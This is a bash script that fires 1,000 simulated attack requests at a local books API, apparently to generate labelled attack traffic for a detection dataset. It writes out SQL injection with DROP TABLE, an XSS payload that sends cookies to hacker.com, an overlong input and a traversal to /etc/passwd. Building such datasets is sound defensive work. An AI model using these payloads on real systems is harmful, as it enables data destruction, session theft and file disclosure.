#!/bin/bash

# --- CONFIGURATION ---
# The header X-Traffic-Type: attack tells the Node.js app to save 
# these results into 'attack_traffic.csv' automatically.
API_URL="http://localhost:5001/api/books"
COMMON_HEADERS="-H 'Content-Type: application/json' -H 'X-Traffic-Type: attack'"

echo "🚀 Starting Automated Attack Simulation (1,000 requests)..."

for i in {1..250}
do
   # 1. HEAVY SQL Injection (High special char count)
   curl -s -H "X-Traffic-Type: attack" -X POST -H "Content-Type: application/json" \
        -d "{\"username\": \"admin\", \"password\": \"' OR 1=1; DROP TABLE books; -- ########## @@@@@@@ %%%%%%%\"}" \
        $API_URL > /dev/null

   # 2. HEAVY XSS (Long script tag + special chars)
   curl -s -H "X-Traffic-Type: attack" -X POST -H "Content-Type: application/json" \
        -d "{\"title\": \"<script>window.location='http://hacker.com/steal?cookie='+document.cookie;</script>\", \"author\": \"Hacker\"}" \
        $API_URL > /dev/null

   # 3. Buffer Overflow (Massive payload: 2000 characters)
   LONG_STR=$(printf 'A%.0s' {1..2000})
   curl -s -H "X-Traffic-Type: attack" -X POST -H "Content-Type: application/json" \
        -d "{\"title\": \"$LONG_STR\", \"author\": \"Malicious\"}" \
        $API_URL > /dev/null

   # 4. Malicious URL/Directory Traversal
   curl -s -H "X-Traffic-Type: attack" "http://localhost:5001/api/books/../../../../etc/passwd?debug=1&admin=true" > /dev/null

   # Progress Update
   if (( $i % 50 == 0 )); then
      echo "✅ Logged $(( $i * 4 )) heavy attacks to attack_traffic.csv..."
   fi
done

echo "✨ ATTACK COLLECTION COMPLETE."